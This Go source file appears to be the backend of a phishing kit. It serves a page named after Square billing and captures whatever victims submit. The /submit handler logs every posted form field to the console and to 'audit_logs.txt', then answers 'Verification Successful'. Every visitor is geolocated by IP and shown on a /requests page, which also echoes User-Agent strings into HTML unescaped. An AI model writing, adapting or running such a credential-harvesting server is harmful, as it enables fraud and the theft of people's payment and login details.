package main

import (
    "encoding/json"
    "fmt"
    "html/template"
    "io"
    "log"
    "net"
    "net/http"
    "os"
    "strings"
    "sync"
    "time"
)

type RequestLog struct {
    Time       time.Time
    Method     string
    Path       string
    IP         string
    UserAgent  string
    GeoCity    string
    GeoCountry string
}

var (
    requestHistory []RequestLog
    historyLock    sync.Mutex
)

// Extract real client IP
func getClientIP(r *http.Request) string {
    // Check X-Forwarded-For (proxy/CDN)
    forwarded := r.Header.Get("X-Forwarded-For")
    if forwarded != "" {
        parts := strings.Split(forwarded, ",")
        return strings.TrimSpace(parts[0])
    }

    // Check X-Real-IP
    realIP := r.Header.Get("X-Real-IP")
    if realIP != "" {
        return realIP
    }

    // Fallback to RemoteAddr
    ip, _, err := net.SplitHostPort(r.RemoteAddr)
    if err != nil {
        return r.RemoteAddr
    }
    return ip
}

func addRequestLog(r *http.Request) {
    ip := getClientIP(r)

    geoCity := "Unknown"
    geoCountry := "Unknown"

    // GeoIP lookup
    resp, err := http.Get("https://ipapi.co/" + ip + "/json/")
    if err == nil {
        defer resp.Body.Close()
        body, _ := io.ReadAll(resp.Body)

        var geo map[string]interface{}
        json.Unmarshal(body, &geo)

        if c, ok := geo["city"].(string); ok {
            geoCity = c
        }
        if c, ok := geo["country_name"].(string); ok {
            geoCountry = c
        }
    }

    // ⭐ LIVE TERMINAL LOG ⭐
    fmt.Printf("[LIVE] %s %s | IP: %s | %s, %s\n",
        r.Method,
        r.URL.Path,
        ip,
        geoCity,
        geoCountry,
    )

    entry := RequestLog{
        Time:       time.Now(),
        Method:     r.Method,
        Path:       r.URL.Path,
        IP:         ip,
        UserAgent:  r.UserAgent(),
        GeoCity:    geoCity,
        GeoCountry: geoCountry,
    }

    historyLock.Lock()
    defer historyLock.Unlock()

    requestHistory = append(requestHistory, entry)
    if len(requestHistory) > 50 {
        requestHistory = requestHistory[len(requestHistory)-50:]
    }
}

func main() {
    tmpl := template.Must(template.ParseFiles("square_billing.html"))

    http.HandleFunc("/", func(w http.ResponseWriter, r *http.Request) {
        addRequestLog(r)
        tmpl.Execute(w, nil)
    })

    http.HandleFunc("/submit", func(w http.ResponseWriter, r *http.Request) {
        addRequestLog(r)

        if r.Method != http.MethodPost {
            http.Error(w, "Invalid method", http.StatusMethodNotAllowed)
            return
        }

        if err := r.ParseForm(); err != nil {
            http.Error(w, "Form parse error", http.StatusBadRequest)
            return
        }

        data := make(map[string]string)
        for key, values := range r.PostForm {
            if len(values) > 0 {
                data[key] = values[0]
            }
        }

        fmt.Printf("[DATA] %v\n", data)

        f, err := os.OpenFile("audit_logs.txt", os.O_APPEND|os.O_CREATE|os.O_WRONLY, 0644)
        if err != nil {
            http.Error(w, "Log write error", http.StatusInternalServerError)
            return
        }
        defer f.Close()

        f.WriteString(fmt.Sprintf("%v\n", data))

        w.Write([]byte("Verification Successful"))
    })

    http.HandleFunc("/requests", func(w http.ResponseWriter, r *http.Request) {
        addRequestLog(r)

        historyLock.Lock()
        defer historyLock.Unlock()

        w.Header().Set("Content-Type", "text/html")
        fmt.Fprintf(w, "<h1>Live Request Log</h1>")

        for _, entry := range requestHistory {
            fmt.Fprintf(w,
                "<p><b>%s</b> %s %s — %s (%s, %s) — %s</p>",
                entry.Time.Format("15:04:05"),
                entry.Method,
                entry.Path,
                entry.IP,
                entry.GeoCity,
                entry.GeoCountry,
                entry.UserAgent,
            )
        }
    })

    fmt.Println("[*] Server running on :5000")
    log.Fatal(http.ListenAndServe(":5000", nil))
}
